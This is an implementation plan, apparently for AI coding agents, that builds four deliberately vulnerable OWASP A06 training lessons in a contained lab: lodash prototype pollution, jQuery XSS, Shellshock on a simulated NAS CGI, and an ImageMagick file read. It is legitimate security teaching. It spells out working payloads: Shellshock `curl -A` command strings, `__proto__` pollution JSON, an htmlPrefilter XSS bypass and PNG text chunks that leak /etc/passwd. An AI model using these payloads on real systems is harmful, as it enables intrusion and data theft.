# A06 Vulnerable and Outdated Components implementation plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** A06 goes live with four lessons. In each one, a Nordvik system runs a component with a published
CVE: an old NAS whose status page is a Bash CGI, the shop's old jQuery, the portal's old lodash, and the
portal's avatar converter on an old ImageMagick. Every lesson has Vulnerable, Naive and Fixed modes and a
five-step lesson in `content/A06/`. Each lesson's first step finds the component's version offline. Each
lesson has stack tests and browser rows, and lands on a page or answer the room can see. The Naive mode is an
"upgrade" that still sits inside the advisory's range, or a filter in front of the old component. The Fixed
mode upgrades out of the range, and its Fix diff shows the version change.

**Architecture:**
- **Shared infrastructure first (Tasks 1–3).**
  - Task 1: spikes that pin every old artefact on arm64 and x86-64.
  - Task 2: the attacker's offline advisory snapshot, `vulncheck.py` and `png-profile.py`.
  - Task 3: the `a06` Compose profile machinery (presenter, containment tests, Reset, `stack.yml`) and the A06
    test harness.
- **Lessons (Tasks 4–7):** each lesson task builds its own target plumbing next to its mode files. Task 7 also adds the
  one new service, `converter`, which runs behind the `a06` profile.
- **Task 8** runs every lesson's payloads against every Fixed mode and sweeps the pinned versions. **Task 9** does
  the docs, standards, screenshots and the whole suite.
- **No new published port, no gateway change, no new capability, no new network.** The converter goes on
  `nordvik` at `10.68.0.17` and answers only the portal.

**Tech Stack:** Express 5 on Node 24 (portal, shop, converter; TypeScript run natively, erasable syntax only).
PHP 8.3 + Apache 2.4 with `mod_cgi` (intranet). GNU Bash 4.3 and ImageMagick 7.1.0, built from pinned source in
discarded build stages. jQuery and lodash fetched at build time and checked against pinned hashes. `parse5` (the
shop's review validator). Python 3 standard library (attacker tools). `node:test` stack tests, Playwright browser
tests.

**Spec:**
- [the A06 design](../specs/2026-12-03-a06-components-design.md). It is owner-approved and binding: the lineup,
  version finding as each lesson's first step, per-process lodash, profiles built now, and the safety fallback;
- [the main design](../specs/2026-11-27-owasptop10-design.md): the A06 catalogue, Architecture (Profiles,
  Platforms), Testing, and containment;
- the demo review's A06 paragraph (`.superpowers/demo-review/planned.md` in the main checkout);
- model plans: [A05](2026-12-01-a05-misconfiguration.md) (the shape) and [A10](2026-11-29-a10-ssrf.md) (a new service
  and its containment).

**Paused:** `log4shell` is paused (docs/backlog.md). This plan builds no part of it. The `a06` profile exists for the
converter only, and the advisory snapshot covers only the four lessons' components.

**Lessons (id → system, component, lesson file, `order`).** Simplest first: Victim pane only, then link and form,
then terminal, then terminal and a new service.

| # | id | system | the component (Vulnerable → Naive → Fixed) | lesson (`content/A06/…`) | order |
|---|---|---|---|---|---|
| 1 | `lodash-pollution` | portal | lodash 4.17.4 → 4.17.10 → 4.17.21 (`merge`) | `server-libraries/lodash-merge.md` | 10 |
| 2 | `jquery-xss` | shop | jQuery 1.8.3 → 3.4.1 → 3.7.1 | `client-libraries/jquery-html.md` | 20 |
| 3 | `shellshock-cgi` | intranet | GNU Bash 4.3 (no patches) → 4.3.26 → the OS's Bash 5.2 | `appliance-firmware/nas-shellshock.md` | 30 |
| 4 | `imagemagick-file-read` | portal + `converter` | ImageMagick 7.1.0-49 → 7.1.0-49 with a tEXt scrubber → the current 7.1.x | `image-processing/imagemagick-profile.md` | 40 |

**What each lesson ends on.** The first step of every lesson, and of every Naive part, is
`/opt/tools/vulncheck.py <url>` in the terminal. In each Naive part it shows that the upgrade is still in range.

| id | Vulnerable lands on | Naive: the plain attack is refused visibly, then | Fixed |
|---|---|---|---|
| `lodash-pollution` | Anna imports settings `{"__proto__":{"isAdmin":true}}` on Account, then `admin` opens "Back office · Customers" (Victim) | the same import leaves `admin` at "You do not have access to the back office.", then `{"constructor":{"prototype":{"isAdmin":true}}}` (CVE-2018-16487) opens it | both refused; a plain import (`{"newsletter":false}`) still works |
| `jquery-xss` | the product page's review deep link `?review=<img …>` rewrites the price to "Sold out: order at nordvik-outlet.example" (Victim) | the same link changes nothing, and a plain `<img onerror>` review is refused by the server's validator; then a review that passes the validator is rewritten by jQuery's `htmlPrefilter` (CVE-2020-11022) and the price changes for every visitor | the link changes nothing; the review shows as an image with alt text |
| `shellshock-cgi` | the NAS status page in the Victim pane shows `GNU bash 4.3.0(1)-release`; `curl -A '() { :; }; …'` returns the CGI's own answer with `uid=33(www-data)`, then the listing of HR's backup share (terminal) | the classic header returns the normal status; then `() { _; } >_[$($())] { …; }` (CVE-2014-6278) runs | both return the normal status |
| `imagemagick-file-read` | the avatar thumbnail Anna downloads holds the converter's `/etc/passwd` (terminal, `png-profile.py read`) | a tEXt `profile` chunk gives "no profile in this image"; a zTXt chunk gives `/srv/converter/media-store.ini`, the avatar store's key | no profile; the thumbnail is still made (96×96) |

**People.** As in A01–A05: the attacker on the portal and the shop is the customer `anna.berg` (`midsommar-pole-7`).
The Victim pane is the visitor's browser (jQuery) or Anna's own browser (lodash). On the intranet, the attacker is
someone on the office network with no staff account.

---

## Global Constraints

Every task's requirements include this section.

**Rulings** (the owner said "go with your recommendations"). Format: `Ruling: <decision> — <why> — <cost if
wrong>`. None of them widens containment.

- **R1.** Ruling: four lessons. `log4shell` stays paused, and nothing of it is built, named in code, or put in the
  snapshot — this is the design's fallback, recorded in docs/backlog.md — cost if wrong: none; it comes back as its
  own plan.
- **R2.** Ruling: **version finding is `/opt/tools/vulncheck.py <url>`**, reading `/opt/advisories/snapshot.json`.
  The snapshot is a self-authored file in the shape of retire.js's repository (per component: `extractors`, which are
  regexes with a `version` group run over the response body, headers and same-origin scripts, and `vulnerabilities`
  with `atOrAbove`, `below`, `identifiers` and `summary`). It holds the public advisory data for exactly `jquery`,
  `lodash`, `bash` and `imagemagick`. Each target shows its version where real products do:
  - jQuery in its file name and banner;
  - lodash and ImageMagick in a `third-party-notices.txt` (licence attribution, which real apps publish);
  - Bash in the NAS status script's own `Shell: GNU bash …` line.

  Why: the network is offline, and Trivy, grype and `npm audit` need a database download; a retire.js-shaped file
  is what such tools really read, and the Naive parts need the tool to show "still in range". Cost if wrong: one
  tool and one data file. The snapshot carries its date and its sources (GHSA/NVD ids), and the lesson says it is a
  snapshot.
- **R3.** Ruling: **every old artefact is fetched in a discarded build stage** by `curl` and checked by
  `sha256sum -c` against a `SHA256SUMS` file committed next to the Dockerfile. Only the built or checked output is
  copied into the final image; no compiler and no `curl` stays behind. lodash is the exception: it comes through
  `npm ci` from a per-mode lockfile, whose `integrity` is the pin. Why: one pattern that works on every BuildKit,
  unlike `ADD --checksum`; it is the "pinned hashes or pinned source" rule. Cost if wrong: an upstream URL moves.
  Task 1 records a mirror URL for each artefact, with the same hash.
- **R4.** Ruling: **Shellshock is the Fjordstore NAS-2400's admin page on the intranet.** Its status panel is
  `cgi-bin/status.cgi`, a Bash CGI run by `mod_cgi`. The mode files are the three CGI scripts
  (`{vulnerable,naive,fixed}.cgi`); they differ only in their shebang and header comment:
  - `#!/opt/bash-4.3.0/bin/bash` (GNU 4.3, no patches);
  - `#!/opt/bash-4.3.26/bin/bash` (patches 001–026: the two emergency Shellshock patches of September 2014);
  - `#!/bin/bash` (the image's Debian Bash 5.2, all fixes).

  The CGI's output is the visible part: `curl` from the attacker box prints the CGI's own answer, and the payload
  prints a `Content-Type` line and a blank line first, so the command's output is the answer's body. Why: the design
  says a 2026 company CGI is implausible, and appliances are where Shellshock lived on; a browser cannot set
  `User-Agent`, so the terminal is the real tool; the Fix diff is the shebang, which is the version change. Cost if
  wrong: none for the lesson.
- **R5.** Ruling: **Shellshock's Naive is Bash 4.3.26.** The classic `() { :; }; cmd` stops working there (patch
  025), but lcamtuf's CVE-2014-6278 form `() { _; } >_[$($())] { cmd; }` still runs, until patch 027 — this is the
  real history of the incomplete Shellshock patches, and an "upgrade" inside the range. Cost if wrong: spike 1.3
  shows the payload failing under `mod_cgi` (for example, because the CGI's working directory is read-only). Then
  Naive becomes "a filter in front": Bash 4.3.0, with an Apache rule that refuses `() {` in `User-Agent` only, and
  the bypass sends the same payload in `Referer`. The plan's fences change accordingly.
- **R6.** Ruling: **the old Bash binaries are used by those two CGI scripts only.** They live under
  `/opt/bash-4.3.0` and `/opt/bash-4.3.26`, mode `0555`, root-owned, and not on `PATH`. `/bin/sh` and `/bin/bash`
  stay the base image's. A static test asserts that no file in `targets/intranet` but the two mode files names
  `/opt/bash-`; a stack test asserts `/bin/bash --version` is 5.x — the other intranet lessons must not run on a
  vulnerable shell — cost if wrong: none.
- **R7.** Ruling: **jQuery's Vulnerable is 1.8.3 with a selector concatenation** in the shared `reviews.js`:
  `$('[data-review="' + id + '"]')` for the `?review=` deep link. Before 1.9.0, `$()` treats a string with a tag
  anywhere in it as HTML (CVE-2012-6708), so the link alone runs the payload. **Naive is jQuery 3.4.1**: the team
  upgraded past the 2019 audit (CVE-2019-11358, fixed in 3.4.0), but 3.4.1 is still inside CVE-2020-11022's range.
  The reviews render with `.append(review.body)`. The server validates each review with `parse5` against an
  allowlist (`b`, `i`, `em`, `strong`, `p`, `br`, `img` with `alt`, `title` and a `/static/` `src`) and stores it
  unchanged. Masato Kinugawa's form `<img alt="<x" title="/><img src=x onerror=…>">` passes the validator, but
  jQuery's `htmlPrefilter` rewrites `<x" title="/>` into an open and close tag, which closes the attribute and makes
  a live `<img onerror>`. **Fixed is 3.7.1.** The mode files are `{vulnerable,naive,fixed}.ts`, each exporting
  `jquery: VendorScript` (the file and its SRI hash). `reviews.js` is the same in every mode. Why: the lesson is
  "your code and your sanitizer were right, the library broke them", and each version step has its own real CVE.
  Cost if wrong: spike 1.4 shows Chromium not running one of the two paths. Then the payload changes, never the
  versions.
- **R8.** Ruling: **XSS proof is a visible change on the shop page**: `document.querySelector('.price').textContent`
  becomes "Sold out: order at nordvik-outlet.example", as in A03's DOM XSS. It is never `alert()` (the Victim frame
  has no `allow-modals`). The payload needs no `"` inside it: the stored form uses backticks inside a single-quoted
  `onerror`. Cost if wrong: none.
- **R9.** Ruling: **lodash runs in one child process per mode.**
  - The portal forks `targets/portal/src/variants/lodash-pollution/child.ts` three times. Each child is the portal's
    own Express code for that one variant and mode, on `127.0.0.1:3201`, `:3202` and `:3203`. The portal proxies
    `/v/lodash-pollution/<mode>/` to it (the `host.ts` supervisor).
  - Each child loads lodash through `createRequire("/opt/lodash/<mode>/")`, where `npm ci` installed that mode's
    `package.json` and lockfile.
  - A child gets a narrowed environment (the `DB_*` values, `TRACE_ENDPOINT`, `PRESENTER_ORIGIN`, `PORTAL_ORIGIN` and
    its mode; no reports URL, no TLS paths).
  - It runs under Node's permission model: `--permission`, read access to `/app` and `/opt/lodash/<mode>` only, no
    `--allow-child-process`, no `--allow-worker`, no writes.
  - A polluted `Object.prototype` therefore lives in one mode's process only. It never reaches the portal, another
    mode, another lesson or another target.
  - The supervisor respawns a child that exits or fails three health pings, waiting 1 s between tries and at most 5
    times a minute. While a child is down, the portal answers 503 with "The settings service is restarting."

  Why: the design requires it; a `node:vm` context does not help, because objects parsed in the main realm carry the
  main realm's prototype. Cost if wrong: spike 1.5 shows that `--permission` with type stripping or `pg` fails. Then
  the child runs without it (narrowed environment only), and `.claude-standards` records why.
- **R10.** Ruling: **Reset clears lodash pollution by restarting the portal** (the lesson's Reset already does that,
  which restarts every child). Tests use a loopback-only hook, `POST /__test/a06/lodash/respawn`, gated like
  `a10ResetHook`, which kills and respawns the three children and answers `ok` once all three are healthy. The
  lesson says "Reset before you present it again". Cost if wrong: none.
- **R11.** Ruling: **lodash's Fix diff is the mode's `package.json`.** The mode files are
  `{vulnerable,naive,fixed}.package.json` (npm's `"//"` key carries the `VULNERABLE ON PURPOSE` line, which npm
  ignores). The lockfiles live in `locks/<mode>/package-lock.json`, so `modeFile` (sorted, first `vulnerable.*`)
  picks the manifest and not the lock. The import code, `settings.ts`, is the same in every mode: it calls
  `merge(stored, imported)`, and the back office checks `user.isAdmin` on a sparse flag object. Why: in A06 the fix
  is the version, and the diff should say so. Cost if wrong: `diff.ts` and lesson-quotes must learn `.json`, which
  Task 3 does.
- **R12.** Ruling: **ImageMagick runs in a new service, `converter`** (`targets/converter`).
  - Placement: on `nordvik` at `10.68.0.17:4100`, behind `profiles: ["a06"]`.
  - `POST /convert/<mode>` answers only `CONVERTER_CLIENTS` (`10.68.0.12`, the portal); `GET /healthz` and
    `GET /version/<mode>` answer anyone on `nordvik`, and say only `ok` or the version.
  - It is not on `backend`, because A10's port-scan lesson asserts exactly three hosts there.
  - It holds no state (every job gets its own tmpfs folder, removed afterwards), so it is in no `resetWith`.
    "Reset everything" restarts it when it exists.

  Why: ImageMagick from source is too heavy for the core stack, and the mail catcher's sender allowlist is the
  established pattern. Cost if wrong: the attacker box could call the converter directly, but it is refused by
  source address; a stack test proves the refusal.
- **R13.** Ruling: **ImageMagick's Naive is a tEXt scrubber in front of the same 7.1.0-49.** The team read the
  write-up, whose proof of concept uses a tEXt chunk, so `naive.ts` passes `scrub: ["tEXt"]`. A zTXt chunk with the
  same `profile` keyword still reaches libpng's text list. **Fixed is the current 7.1.x release** with no scrubber
  (the diff is the `magick` path, which names the version). Every mode applies the same lab bounds, outside the
  Fix diff:
  - a `policy.xml` with the PNG coder only, no delegates, and resource limits;
  - 512 KiB per upload and 2048×2048 pixels at most;
  - a 5 s timeout, two jobs at once and eight queued;
  - `execFile` with no shell, and a minimal environment.

  Why: "a filter in front" is the design's other Naive form, and a second build of the same old version would teach
  nothing. Cost if wrong: spike 1.6 shows zTXt is not read. Then the scrubber drops tEXt chunks whose keyword is
  exactly `profile` (case-sensitive), and the bypass uses `Profile` (ImageMagick compares case-insensitively).
- **R14.** Ruling: **the avatar upload is a raw `PUT`/`POST` of `image/png`** (`express.raw`, 512 KiB) from the
  terminal, and the page's own uploader (`/static/a06/avatar.js`) sends the same request. No multipart parser is
  added. The guided stage cannot attach a file, so the lesson's steps are terminal steps. Cost if wrong: none.
- **R15.** Ruling: **the `a06` profile machinery** is shaped like this:
  - `presenter/src/config.ts` gains `optional: OptionalService[]`, each `{ name, label, profile, healthUrl }`. Today
    there is one: `{ name: "converter", label: "image converter", profile: "a06", healthUrl:
    "http://10.68.0.17:4100/healthz" }`.
  - Lesson front matter gains an optional `needs: <name>[, …]`, validated against `optional`.
  - The variant page probes `[target, "attacker", ...needs]`. The first missing one shows `notRunning` with
    `docker compose --profile a06 up -d converter` (`startCommand(service)`). `/api/status` includes the optional
    services.
  - No optional service may appear in any `resetWith`; a unit test asserts it (R12).
  - The containment test reads `docker compose --profile a06 config`. It asserts that only the services in
    `PROFILED` (`converter: "a06"`) carry `profiles`, that no core service `depends_on` a profiled one, and that the
    plain config (no profile) has every core service and no converter.
  - `test/stack/containment-runtime.test.ts` expects the converter among the resettable containers when it runs.
  - `stack.yml`, README and CLAUDE.md use `docker compose --profile a06 up -d --build --wait` and
    `docker compose --profile a06 down`.

  Why: it is what the design asks for and nothing more; A05's and A10's services stay in the core, as the design
  says. Cost if wrong: a presenter who skips `--profile a06` sees the hint instead of a broken upload.
- **R16.** Ruling: **no Dependabot ignore rules are added.** None of the old components is in a manifest Dependabot
  reads: the lodash manifests are named `<mode>.package.json`, and jQuery, Bash and ImageMagick come from
  `SHA256SUMS`. `targets/converter` joins the `docker` directories (its base image stays current).
  `test/unit/a06-pins.test.ts` asserts each pinned version, and that the root `package-lock.json` holds no `lodash`
  below 4.17.21 and no `jquery`. `.claude-standards` records each old component as an audit waiver: where it is
  pinned, its CVEs, and why. Cost if wrong: a scanner that walks every lockfile (for example `claude-audit`) reports
  `locks/*`; the waiver names them.
- **R17.** Ruling: per-mode state. Reviews carry `scope = 'jquery-xss/<mode>'` (`a06_reviews`), avatars carry
  `scope = 'imagemagick-file-read/<mode>'` (`a06_avatars`), lodash preferences live in each child's memory, and
  cookies sit on the mode's path — the commonest false failure in A02–A05 was another mode's leftovers. Cost if
  wrong: none.
- **R18.** Ruling: `cwe` is the component flaw's own weakness (CWE-1321, CWE-79, CWE-78, CWE-200), and every Recap
  also names CWE-1104 (unmaintained third-party components) and links the OWASP Vulnerable Dependency Management
  Cheat Sheet — the flaw's CWE is the more useful link, and the category is said in prose. Cost if wrong: four
  front-matter values.
- **R19.** Ruling: **a lesson whose content a safety check refuses while it is being built pauses.** Its task stops,
  a docs/backlog.md entry under "A06 lessons paused for the owner's decision" records what was refused, and the
  other lessons go on. Nothing is reworded to get past a refusal. Task 8's matrix and Task 9's counts then cover only
  the lessons that exist. Cost if wrong: none.
- **R20.** Ruling: no version bump; the owner numbers releases. Cost if wrong: none.
- **R21.** Ruling: the `demo-budget` lesson count rises by one in each lesson task (65 → 69). Cost if wrong: CI fails
  after the first lesson.
- **R22.** Ruling: **one machine-wide stack lock** (CLAUDE.md's rule, unchanged):
  `mkdir /Users/zeta/Desktop/code/OWASPtop10/.superpowers/stack.lock` with `owner` inside, and `rm -rf` when done or
  failed. Wait while it or any `/Users/zeta/Desktop/code/OWASPtop10/.superpowers/sdd/*/stack.lock` exists (retry
  every 30 s). Build from this worktree with `--force-recreate`, and say afterwards that the shared stack runs a06's
  images until main is rebuilt. Cost if wrong: two sessions' tests fail each other.

**Containment (unchanged invariants; Task 3 and Task 7 extend the tests):**
- `converter` is hardened like a target:
  - `*locked` (read-only, `/tmp` tmpfs `size=16m`, `no-new-privileges`, `cap_drop: [ALL]`), user `node`, label
    `nordvik.resettable: "true"`;
  - `mem_limit: 192m`, `pids_limit: 32`;
  - `nordvik` only, at the fixed `10.68.0.17` (below `.128`), no `ports`, a healthcheck;
  - `CONVERTER_LISTEN: 10.68.0.17:4100` (no wildcard, refused at start otherwise) and
    `CONVERTER_CLIENTS: 10.68.0.12`.
- The portal gains `CONVERTER_URL: http://10.68.0.17:4100` and **no** `depends_on` on the converter, so a plain
  `docker compose up` still starts. The lodash children listen on loopback only.
- The intranet gains `a2enmod cgi`. `ScriptAliasMatch` maps only
  `^/v/shellshock-cgi/(vulnerable|naive|fixed)/cgi-bin/status\.cgi$` to `/var/www/src/variants/shellshock-cgi/$1.cgi`.
  A `<Directory>` with a `<FilesMatch "^(vulnerable|naive|fixed)\.cgi$">` grants just those three. Shellshock gives
  www-data commands inside the intranet, which A03's command injection already does, within the same 256m/128-pid
  bounds.
- No gateway file changes. No presenter CSP change. No new `cap_add`. No new network. The attacker joins nothing new.
- The `nordvik` network's comment lists the fixed addresses `.10`–`.17` and `.20`.

**Fake secrets:** `DEMO-MEDIA-STORE-KEY-NOT-REAL` in `/srv/converter/media-store.ini`, written by one `RUN printf`
in `targets/converter/Dockerfile` whose line ends with `# secret-scan:allow`. No other secret is added. Anna's
password is the existing demo one.

**Vulnerable-on-purpose marking:**
- How each kind of mode file is marked:
  - `.ts` files start with `// VULNERABLE ON PURPOSE: A06 <id>`;
  - `.cgi` files carry it as `# …` on line 2, after the shebang;
  - `.package.json` files carry it as the first key, `"//": "VULNERABLE ON PURPOSE: A06 lodash-pollution: …"`.
- The next line (or the `"//"` text) names the CVE and, for Naive, the bypass.
- Vulnerable lines carry `nosemgrep` where the language has comments; JSON and the shebang cannot, which
  `.claude-standards` records.
- Task 3 extends the marker test to `.cgi` and `.json`.
- Each file goes in `.claude-standards` under "Intentional vulnerabilities", heading "A06", with its component, CVE
  and Semgrep result.

**Lesson format** (CLAUDE.md is the reference):
- Front matter:
  - `category: A06`, `target`, `entry`, `modes: vulnerable, naive, fixed`, `order`, `cwe`, `severity`,
    `severity_reason`, `cheatsheet`, `source`;
  - `needs: converter` on `imagemagick-file-read` only;
  - `guide-<n>-field` (and `-submit`) on every `victim` fence;
  - **`guide-<n>-why` on every step** (at most 300 characters);
  - `copy: <n>` where sign-ins come before the payload.
- Exactly `## What`, `## Demo`, `## Why`, `## Fix`, `## Recap`. The Demo has `**1. Vulnerable.**`,
  `**2. Naive fix.**` and `**3. Fixed.**`. The stage plays only the Vulnerable part, so that part runs from the
  version check to the landing on its own.
- Why quotes the flawed line from the variant's source, plus the vulnerable library line where it is quotable. Fix
  centres on the version diff and names the advisory's "fixed in" version. Recap links the flaw's CWE, CWE-1104, and
  `Vulnerable_Dependency_Management_Cheat_Sheet.html`.
- Each What says in one line that a dependency you never wrote is still your code, and whose view the Victim pane is.
- The terminal appears only where it is the real tool: `vulncheck.py`, `curl` (Shellshock, uploads),
  `portal-login.py` and `png-profile.py`. No `grep -o` landings.

| id | `target` | `entry` | `cwe` | `severity` | `severity_reason` |
|---|---|---|---|---|---|
| `lodash-pollution` | portal | `login` | CWE-1321 | 5 | One settings import makes every customer of the portal an administrator |
| `jquery-xss` | shop | `products/wool-blanket` | CWE-79 | 3 | Any visitor of the product page runs the attacker's script |
| `shellshock-cgi` | intranet | `status` | CWE-78 | 5 | Anyone on the office network runs commands on the NAS |
| `imagemagick-file-read` | portal | `login` | CWE-200 | 4 | Reads any file the image service can, the avatar store's key included |

`vulnerability` names: "Outdated server library", "Outdated client library", "Outdated appliance firmware",
"Outdated image library". `source`:
- `portal/src/variants/lodash-pollution`;
- `shop/src/variants/jquery-xss`;
- `intranet/src/variants/shellshock-cgi`;
- `converter/src/variants/imagemagick-file-read`.

**Tests (names, places, rules):**
- Stack tests: `test/stack/a06-<id>.test.ts`, `test/stack/a06-converter.test.ts`, `test/stack/a06-pins.test.ts` and
  `test/stack/a06-fixed-matrix.test.ts`.
- Unit tests: `test/unit/a06-snapshot.test.ts`, `a06-pins.test.ts`, `png-chunks.test.ts`, `shop-a06.test.ts`,
  `portal-a06.test.ts`, `presenter-optional.test.ts`.
- Browser tests: one table, `test/browser/a06-components.spec.ts`.
- `beforeEach` resets with the Task 3 helpers; `afterEach(closeTraceCursors)`; one file at a time; fences are
  picked with `demoFence(lesson, where, match)`, and terminal fences run through `inAttacker` with a 10 s bound.
- **No fake demos:** Vulnerable lands; Naive refuses the plain attack and its bypass lands; Fixed refuses both while
  the legitimate use works. Write the failing test first.
- Matched texts avoid apostrophes ("You do not have access to the back office.").

**It has to feel real / fits the pane:**
- New target pages are light only, with `frame.js` and `data-presenter-origin`, no inline scripts,
  `autocomplete="off"`, `QUIET` inputs, and "Customer name" labels.
- The NAS page is the Fjordstore vendor's own console look (`fjordstore.css`, light). Its status text is drawn with
  `textContent`.
- Every landing fits the Victim pane at 1280×800 and 1920×950 without scrolling.
- `third-party-notices.txt` is `text/plain` in the attribution format real builds publish (for example Angular's
  `3rdpartylicenses.txt`).

---

## Review Focus

Every lesson review first asks the owner's three questions (memory "demo priorities"): is it **realistic**,
**simple** and **visual**? Then these five, most likely to bite first:

1. **A pinned artefact that is not the version the lesson says.** If a build pulls a patched Bash, a newer jQuery, a
   lodash the lockfile did not pin, or an ImageMagick with the fix backported, the attack fails. Or a Fixed mode is
   still vulnerable.
   - Owner: Task 8's `a06-pins.test.ts`. In the running images:
     - each CGI's `$BASH_VERSION`, through the status page: `4.3.0(1)`, `4.3.26(1)`, `5.`;
     - each child's `require("lodash/package.json").version`;
     - each served jQuery file's sha256 against `SHA256SUMS`;
     - `GET /version/<mode>` on the converter.
   - `vulncheck.py` on each Fixed base prints "no known advisories".
2. **Pollution that escapes its mode.**
   - Owner: Task 4. After `{"__proto__":{"isAdmin":true}}` on Vulnerable, all of these still answer "You do not have
     access" or their usual page: Naive's and Fixed's `admin`, the plain portal's `/app/admin` as Anna, A01's
     `vertical-admin-api` back office, and the portal's own `/healthz`.
   - The respawn hook clears it.
   - A child killed with `SIGKILL` comes back within 5 s, and its mode answers 503 "The settings service is
     restarting." meanwhile.
3. **The profile machinery breaking the core stack.**
   - Owner: Task 3.
   - Without `--profile a06`:
     - `docker compose config` has every core service and no converter;
     - the portal has no `depends_on` on it;
     - the presenter's `imagemagick-file-read` page shows `docker compose --profile a06 up -d converter`;
     - "Reset everything" succeeds while the converter does not exist (a unit test with a fake resetter, and a stack
       test with the converter stopped).
   - The containment rules hold for the converter under `--profile a06`.
4. **A Fixed that breaks the feature.**
   - Owners: Tasks 4–7. Each Fixed test proves the legitimate use:
     - the import `{"newsletter":false}` shows "Newsletter: off";
     - a review `<b>Warm and soft</b>` renders bold;
     - the NAS status page lists `Volume 1` on Fixed;
     - a plain PNG avatar becomes a 96×96 thumbnail.
5. **An old component reachable beyond its lesson.**
   - Owners: Task 6 (R6: no other file names `/opt/bash-`, `/bin/bash` is 5.x, and only the three CGI files are
     executable through Apache: `cgi-bin/other.cgi`, `cgi-bin/../naive.cgi`, `%2e%2e` forms and a `.cgi` path under
     another variant all give 404).
   - Task 7: the converter refuses `/convert/*` from the attacker box (`10.68.0.20`) and from the presenter; a PNG
     over 512 KiB, a 4096×4096 PNG, a non-PNG and an SVG are refused before `magick` runs; the converter's
     `/proc/self/environ` read through the lesson's own bypass shows no portal or database value.
   - Task 4: each child's `process.permission.has("child")` is `false`.

---

### Task 1: Spikes that pin every artefact

**Files:**
- Create `targets/intranet/bash/SHA256SUMS`, `targets/shop/vendor/SHA256SUMS` and `targets/converter/SHA256SUMS`, as
  the spikes settle them.
- Record the results in the ledger (`.superpowers/sdd/2026-12-03-a06/spikes.md` in the main checkout, uncommitted).

- [ ] **Step 1: Spikes, under the stack lock (R22) where they touch the stack.** Use throwaway containers. Pass
  criteria on **both arm64 and x86-64** (`docker buildx build --platform linux/arm64,linux/amd64`, or QEMU for the
  second):
  1. **Bash 4.3 from source.** In a stage `FROM` the intranet's own `php:8.3-apache@sha256:…` digest, with
     `build-essential` installed (discarded):
     - fetch `https://ftp.gnu.org/gnu/bash/bash-4.3.tar.gz` and `bash-4.3-patches/bash43-001` … `-026`, with a
       mirror URL recorded for each, and record every sha256;
     - build with `./configure --prefix=/opt/bash-4.3.0 --without-bash-malloc --disable-nls`, adding whatever `CFLAGS`
       the base's gcc needs (for example `-std=gnu17 -Wno-error=implicit-function-declaration -Wno-error=implicit-int
       -Wno-error=incompatible-pointer-types`), and replace `support/config.{guess,sub}` if aarch64 is not
       recognised;
     - build the same with patches 001–026 into `/opt/bash-4.3.26`.

     Pass: `bash --version` prints `4.3.0(1)-release` and `4.3.26(1)-release`; and on the final image (no compiler
     left), `env x='() { :; }; echo vuln' /opt/bash-4.3.0/bin/bash -c :` prints `vuln`, while 4.3.26 does not.
  2. **mod_cgi.** Enable `a2enmod cgi` in the intranet image, with the `ScriptAliasMatch` from Global Constraints.
     Pass:
     - a CGI with `#!/opt/bash-4.3.0/bin/bash` answers;
     - `curl -A '() { :; }; echo Content-Type: text/plain; echo; id'` returns `uid=33(www-data)` as the body;
     - the CGI's working directory (read-only) is noted.
  3. **CVE-2014-6278 under mod_cgi on 4.3.26.** `curl -A '() { _; } >_[$($())] { echo Content-Type: text/plain; echo;
     id; }'` returns `uid=33`. If it does not (for example, because the redirection into the read-only folder aborts
     it), try `>_[$($())]` variants from lcamtuf's write-up. If none works, apply R5's fallback and note it.
     `/bin/bash` (5.2) runs neither payload.
  4. **jQuery in Chromium**, in a throwaway page in the Victim frame:
     - fetch `https://code.jquery.com/jquery-1.8.3.min.js`, `jquery-3.4.1.min.js` and `jquery-3.7.1.min.js`, plus
       the npm tarball as a mirror (`jquery@3.4.1`, `jquery@3.7.1`; 1.8.3 from the jQuery CDN and the Google Hosted
       Libraries mirror), and record each sha256 and SRI sha384;
     - pass: `$('[data-review="' + q + '"]')` with `q = <img src=x onerror=…>` runs on 1.8.3 and throws a selector
       error on 3.4.1 and 3.7.1;
     - pass: `.append('<img alt="<x" title="/><img src=x onerror=…>">')` runs on 3.4.1 and not on 3.7.1;
     - pass: `parse5`'s fragment parse of that string yields one `img` with only `alt` and `title`.
  5. **lodash per process.** Pass:
     - `npm ci` of a one-dependency lockfile for `lodash@4.17.4`, `4.17.10` and `4.17.21`;
     - `merge({}, JSON.parse('{"__proto__":{"isAdmin":true}}'))` pollutes on 4.17.4 only;
     - `merge({}, JSON.parse('{"constructor":{"prototype":{"isAdmin":true}}}'))` pollutes on 4.17.4 and 4.17.10, not
       4.17.21;
     - `node --permission --allow-fs-read=/app/* --allow-fs-read=/opt/lodash/vulnerable/* child.ts` starts with type
       stripping, connects to Postgres with `pg`, and has `process.permission.has("child") === false`.

     If the permission model fails, apply R9's fallback.
  6. **ImageMagick 7.1.0-49 and the current 7.1.x from source.** In a stage `FROM` the converter's base
     (`node:24-<debian>-slim@sha256:…`), with `build-essential libpng-dev zlib1g-dev pkg-config` installed (discarded):
     - fetch `https://imagemagick.org/archive/releases/ImageMagick-7.1.0-49.tar.xz` (mirror: the GitHub tag tarball)
       and the current release (the newest `7.1.x` there, at least 7.1.0-52), and record the sha256s;
     - build `--prefix=/opt/imagemagick-<ver> --disable-shared --enable-static --disable-openmp --without-x
       --without-magick-plus-plus --without-perl --disable-docs --with-png`;
     - pass: on the final image (runtime `libpng16` and `zlib` only), `magick in.png -resize 96x96 out.png` with
       a tEXt `profile=/etc/passwd` embeds the file as a raw profile on 7.1.0-49 and not on the current release;
     - pass: a **zTXt** chunk with the same keyword also embeds on 7.1.0-49 (else R13's fallback, and check that
       `Profile` is read);
     - pass: the lab `policy.xml` (coder PNG only, delegates none, `@*` paths none, memory 64MiB, width/height 2048,
       time 5) does not stop the read;
     - pass: a 4096×4096 PNG is refused.
  7. **Compose profiles.** On the owner's Compose version:
     - `docker compose up -d --wait` without the profile starts no converter;
     - `docker compose --profile a06 up -d converter` starts it;
     - note whether a plain `docker compose down` removes a running profiled container. Either way, docs use
       `--profile a06 down`.
- [ ] **Step 2:** Write the three `SHA256SUMS` files (format `<sha256>  <file name>`, plus a `# url` comment and a
  `# mirror` comment per line) and the pinned versions into the ledger. If a spike fails without a fallback, stop and
  report it before Task 2.
- [ ] **Step 3: Commit** "A06 spikes: pinned hashes for Bash 4.3, jQuery and ImageMagick".

### Task 2: The offline advisory snapshot and the attacker's tools

**Files:**
- Create:
